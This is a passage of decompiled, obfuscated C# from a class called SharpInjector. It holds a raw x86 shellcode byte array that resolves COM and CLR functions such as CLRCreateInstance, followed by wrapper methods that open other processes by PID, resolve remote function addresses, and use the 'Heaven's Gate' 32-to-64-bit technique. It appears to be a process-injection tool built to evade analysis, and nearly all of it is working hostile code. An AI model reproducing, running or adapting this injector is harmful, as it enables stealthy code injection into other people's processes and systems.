					198, 64, 9, 108, 198, 64, 10, 108, 198, 64,
					11, 0, 80, 80, 255, 147, 56, 1, 0, 0,
					137, 131, 64, 1, 0, 0, 88, 80, 232, 124,
					3, 0, 0, 106, 13, 232, 88, 3, 0, 0,
					198, 0, 111, 198, 64, 1, 108, 198, 64, 2,
					101, 198, 64, 3, 97, 198, 64, 4, 117, 198,
					64, 5, 116, 198, 64, 6, 51, 198, 64, 7,
					50, 198, 64, 8, 46, 198, 64, 9, 100, 198,
					64, 10, 108, 198, 64, 11, 108, 198, 64, 12,
					0, 80, 80, 255, 147, 56, 1, 0, 0, 137,
					131, 68, 1, 0, 0, 88, 80, 232, 45, 3,
					0, 0, 106, 16, 232, 9, 3, 0, 0, 198,
					0, 83, 198, 64, 1, 97, 198, 64, 2, 102,
					198, 64, 3, 101, 198, 64, 4, 65, 198, 64,
					5, 114, 198, 64, 6, 114, 198, 64, 7, 97,
					198, 64, 8, 121, 198, 64, 9, 67, 198, 64,
					10, 114, 198, 64, 11, 101, 198, 64, 12, 97,
					198, 64, 13, 116, 198, 64, 14, 101, 198, 64,
					15, 0, 80, 80, 255, 179, 68, 1, 0, 0,
					255, 147, 60, 1, 0, 0, 131, 248, 0, 15,
					132, 143, 2, 0, 0, 137, 131, 72, 1, 0,
					0, 88, 80, 232, 195, 2, 0, 0, 106, 14,
					232, 159, 2, 0, 0, 198, 0, 83, 198, 64,
					1, 97, 198, 64, 2, 102, 198, 64, 3, 101,
					198, 64, 4, 65, 198, 64, 5, 114, 198, 64,
					6, 114, 198, 64, 7, 97, 198, 64, 8, 121,
					198, 64, 9, 76, 198, 64, 10, 111, 198, 64,
					11, 99, 198, 64, 12, 107, 198, 64, 13, 0,
					80, 80, 255, 179, 68, 1, 0, 0, 255, 147,
					60, 1, 0, 0, 131, 248, 0, 15, 132, 45,
					2, 0, 0, 137, 131, 76, 1, 0, 0, 88,
					80, 232, 97, 2, 0, 0, 106, 16, 232, 61,
					2, 0, 0, 198, 0, 83, 198, 64, 1, 97,
					198, 64, 2, 102, 198, 64, 3, 101, 198, 64,
					4, 65, 198, 64, 5, 114, 198, 64, 6, 114,
					198, 64, 7, 97, 198, 64, 8, 121, 198, 64,
					9, 85, 198, 64, 10, 110, 198, 64, 11, 108,
					198, 64, 12, 111, 198, 64, 13, 99, 198, 64,
					14, 107, 198, 64, 15, 0, 80, 80, 255, 179,
					68, 1, 0, 0, 255, 147, 60, 1, 0, 0,
					131, 248, 0, 15, 132, 195, 1, 0, 0, 137,
					131, 80, 1, 0, 0, 88, 80, 232, 247, 1,
					0, 0, 106, 15, 232, 211, 1, 0, 0, 198,
					0, 83, 198, 64, 1, 121, 198, 64, 2, 115,
					198, 64, 3, 65, 198, 64, 4, 108, 198, 64,
					5, 108, 198, 64, 6, 111, 198, 64, 7, 99,
					198, 64, 8, 83, 198, 64, 9, 116, 198, 64,
					10, 114, 198, 64, 11, 105, 198, 64, 12, 110,
					198, 64, 13, 103, 198, 64, 14, 0, 80, 80,
					255, 179, 68, 1, 0, 0, 255, 147, 60, 1,
					0, 0, 131, 248, 0, 15, 132, 93, 1, 0,
					0, 137, 131, 84, 1, 0, 0, 88, 80, 232,
					145, 1, 0, 0, 106, 22, 232, 109, 1, 0,
					0, 198, 0, 83, 198, 64, 1, 97, 198, 64,
					2, 102, 198, 64, 3, 101, 198, 64, 4, 65,
					198, 64, 5, 114, 198, 64, 6, 114, 198, 64,
					7, 97, 198, 64, 8, 121, 198, 64, 9, 67,
					198, 64, 10, 114, 198, 64, 11, 101, 198, 64,
					12, 97, 198, 64, 13, 116, 198, 64, 14, 101,
					198, 64, 15, 86, 198, 64, 16, 101, 198, 64,
					17, 99, 198, 64, 18, 116, 198, 64, 19, 111,
					198, 64, 20, 114, 198, 64, 21, 0, 80, 80,
					255, 179, 68, 1, 0, 0, 255, 147, 60, 1,
					0, 0, 131, 248, 0, 15, 132, 219, 0, 0,
					0, 137, 131, 88, 1, 0, 0, 88, 80, 232,
					15, 1, 0, 0, 106, 12, 232, 235, 0, 0,
					0, 198, 0, 86, 198, 64, 1, 97, 198, 64,
					2, 114, 198, 64, 3, 105, 198, 64, 4, 97,
					198, 64, 5, 110, 198, 64, 6, 116, 198, 64,
					7, 73, 198, 64, 8, 110, 198, 64, 9, 105,
					198, 64, 10, 116, 198, 64, 11, 0, 80, 80,
					255, 179, 68, 1, 0, 0, 255, 147, 60, 1,
					0, 0, 131, 248, 0, 15, 132, 129, 0, 0,
					0, 137, 131, 92, 1, 0, 0, 88, 80, 232,
					181, 0, 0, 0, 106, 18, 232, 145, 0, 0,
					0, 198, 0, 67, 198, 64, 1, 76, 198, 64,
					2, 82, 198, 64, 3, 67, 198, 64, 4, 114,
					198, 64, 5, 101, 198, 64, 6, 97, 198, 64,
					7, 116, 198, 64, 8, 101, 198, 64, 9, 73,
					198, 64, 10, 110, 198, 64, 11, 115, 198, 64,
					12, 116, 198, 64, 13, 97, 198, 64, 14, 110,
					198, 64, 15, 99, 198, 64, 16, 101, 198, 64,
					17, 0, 80, 80, 255, 179, 64, 1, 0, 0,
					255, 147, 60, 1, 0, 0, 131, 248, 0, 116,
					19, 137, 131, 96, 1, 0, 0, 88, 80, 232,
					71, 0, 0, 0, 184, 1, 0, 0, 0, 195,
					184, 0, 0, 0, 0, 195, 87, 86, 81, 139,
					76, 36, 16, 139, 116, 36, 20, 139, 124, 36,
					24, 138, 6, 136, 7, 70, 71, 73, 117, 247,
					89, 94, 95, 194, 12, 0, 139, 68, 36, 4,
					81, 82, 137, 193, 255, 147, 52, 1, 0, 0,
					81, 106, 8, 80, 255, 147, 44, 1, 0, 0,
					90, 89, 194, 4, 0, 85, 139, 108, 36, 8,
					255, 147, 52, 1, 0, 0, 85, 106, 0, 80,
					255, 147, 48, 1, 0, 0, 93, 194, 4, 0,
					106, 16, 232, 195, 255, 255, 255, 199, 0, 141,
					24, 128, 146, 102, 199, 64, 4, 142, 14, 102,
					199, 64, 6, 103, 72, 198, 64, 8, 179, 198,
					64, 9, 12, 198, 64, 10, 127, 198, 64, 11,
					168, 198, 64, 12, 56, 198, 64, 13, 132, 198,
					64, 14, 232, 198, 64, 15, 222, 195, 106, 16,
					232, 137, 255, 255, 255, 199, 0, 158, 219, 50,
					211, 102, 199, 64, 4, 179, 185, 102, 199, 64,
					6, 37, 65, 198, 64, 8, 130, 198, 64, 9,
					7, 198, 64, 10, 161, 198, 64, 11, 72, 198,
					64, 12, 132, 198, 64, 13, 245, 198, 64, 14,
					50, 198, 64, 15, 22, 195, 106, 16, 232, 79,
					255, 255, 255, 199, 0, 210, 209, 57, 189, 102,
					199, 64, 4, 47, 186, 102, 199, 64, 6, 106,
					72, 198, 64, 8, 137, 198, 64, 9, 176, 198,
					64, 10, 180, 198, 64, 11, 176, 198, 64, 12,
					203, 198, 64, 13, 70, 198, 64, 14, 104, 198,
					64, 15, 145, 195, 106, 16, 232, 21, 255, 255,
					255, 199, 0, 34, 103, 47, 203, 102, 199, 64,
					4, 58, 171, 102, 199, 64, 6, 210, 17, 198,
					64, 8, 156, 198, 64, 9, 64, 198, 64, 10,
					0, 198, 64, 11, 192, 198, 64, 12, 79, 198,
					64, 13, 163, 198, 64, 14, 10, 198, 64, 15,
					62, 195, 106, 16, 232, 219, 254, 255, 255, 199,
					0, 35, 103, 47, 203, 102, 199, 64, 4, 58,
					171, 102, 199, 64, 6, 210, 17, 198, 64, 8,
					156, 198, 64, 9, 64, 198, 64, 10, 0, 198,
					64, 11, 192, 198, 64, 12, 79, 198, 64, 13,
					163, 198, 64, 14, 10, 198, 64, 15, 62, 195,
					106, 16, 232, 161, 254, 255, 255, 199, 0, 220,
					150, 246, 5, 102, 199, 64, 4, 41, 43, 102,
					199, 64, 6, 99, 54, 198, 64, 8, 173, 198,
					64, 9, 139, 198, 64, 10, 196, 198, 64, 11,
					56, 198, 64, 12, 156, 198, 64, 13, 242, 198,
					64, 14, 167, 198, 64, 15, 19, 195, 139, 131,
					200, 0, 0, 0, 80, 255, 147, 84, 1, 0,
					0, 195, 139, 131, 204, 0, 0, 0, 80, 255,
					147, 84, 1, 0, 0, 195, 106, 16, 232, 75,
					254, 255, 255, 80, 255, 147, 92, 1, 0, 0,
					195
				};
				return;
			default:
				XU91ICSMIUXLwtJ44QM.xR0PMLbeVc();
				num2 = 2;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_eb3a15d58c584d2b94de1658e296d4b2 != 0)
				{
					num2 = 2;
				}
				break;
			}
		}
	}

	internal static bool lTeHigU1pM98uMdCfvC()
	{
		return wCkQw7UOnWdCJsLJOTS == null;
	}

	internal static SharpInjector HJpBYgU4dFsDT6fQmyM()
	{
		return wCkQw7UOnWdCJsLJOTS;
	}

	internal static IntPtr Wph586UR8LueVYZHe18(int pid)
	{
		return GetProcessHandleWithRequiredRights(pid);
	}

	internal static bool fsLFmDUXgcPMKD2mgP7(IntPtr P_0, IntPtr P_1)
	{
		return P_0 == P_1;
	}

	internal static bool FIvUOTU5j7lKYXcxVgQ()
	{
		return Environment.Is64BitOperatingSystem;
	}

	internal static object zcIf25UmBEyM8O8SQbI()
	{
		return GetCurrentSelfBytes();
	}

	internal static void rHP8g7Ug45yRWub9pt8(object P_0, int P_1, object P_2, int P_3, int P_4)
	{
		Buffer.BlockCopy((Array)P_0, P_1, (Array)P_2, P_3, P_4);
	}

	internal static Type Nwbd9KUTRW1GCafQeMm(object P_0)
	{
		return ((MemberInfo)P_0).DeclaringType;
	}

	internal static object SZ9HfuUIP9LT7uEUBxv(object P_0)
	{
		return ((Delegate)P_0).Method;
	}

	internal static object jfXvk7UQFhRAquFc9V1()
	{
		return Assembly.GetExecutingAssembly();
	}

	internal static object WfBlp8UAe1ctZDKyYa7(object P_0)
	{
		return ((Assembly)P_0).ManifestModule;
	}

	internal static object buohuaUtjKvDG9sBAsN(object P_0, object P_1, object P_2)
	{
		return (string?)P_0 + (string?)P_1 + (string?)P_2;
	}

	internal static uint k5yaDxUnUoaHeyPQN8N(IntPtr hProcess, uint hModule, object P_2)
	{
		return Utils32.GetRemoteProcAddress32Bit(hProcess, hModule, (string)P_2);
	}

	internal static object dhWnFuUzSCQkbFu1oSE(uint P_0)
	{
		return BitConverter.GetBytes(P_0);
	}

	internal static int bNjef0BJWHBrC6HbBMg(object P_0)
	{
		return ((string)P_0).Length;
	}

	internal static object vfu6yYBNuuDxXQRb35G()
	{
		return Encoding.Unicode;
	}

	internal static object hXayqqBZGFEGFS0SH7Q(object P_0, object P_1)
	{
		return ((Encoding)P_0).GetBytes((string)P_1);
	}

	internal static object YrKa1FBuCTp2WsWQNwZ(object P_0)
	{
		return ((List<byte>)P_0).ToArray();
	}

	internal static UIntPtr cjk3YHBifQTJaiW4WU2(ulong P_0)
	{
		return (UIntPtr)P_0;
	}

	internal static void tPXLufB8h36VyJ5f5G0(IntPtr P_0)
	{
		Marshal.FreeHGlobal(P_0);
	}

	internal static ulong AaANcaBM7unX9HRwP8L(IntPtr hProcess, ulong hModule, object P_2)
	{
		return Utils64.GetRemoteProcAddress64Bit(hProcess, hModule, (string)P_2);
	}

	internal static long kpOUcOBK0R6nVfpex83(IntPtr P_0)
	{
		return (long)P_0;
	}

	internal static object rt7LPkBSCwNfaiRf6F3(ulong P_0)
	{
		return BitConverter.GetBytes(P_0);
	}

	internal static bool OisOUcBLhpjRUJLGUkI()
	{
		return Environment.Is64BitProcess;
	}

	internal static void q8Btg8BGtoClN8eL6jT(IntPtr P_0, long P_1)
	{
		Marshal.WriteInt64(P_0, P_1);
	}

	internal static Type x1A0PcBpqa7mepRkTKL(RuntimeTypeHandle P_0)
	{
		return Type.GetTypeFromHandle(P_0);
	}

	internal static ulong MEN970BUm1h1I3f35hm(object P_0)
	{
		return HeavensGate.GetModuleHandle64((string)P_0);
	}

	internal static ulong XAiTRJBB8gFaW1yTXuc(ulong ModuleHandle, object P_1)
	{
		return HeavensGate.GetProcAddress64(ModuleHandle, (string)P_1);
	}

	internal static IntPtr rDawfDBjo9ld11GiAPe(int P_0)
	{
		return Marshal.AllocHGlobal(P_0);
	}
}
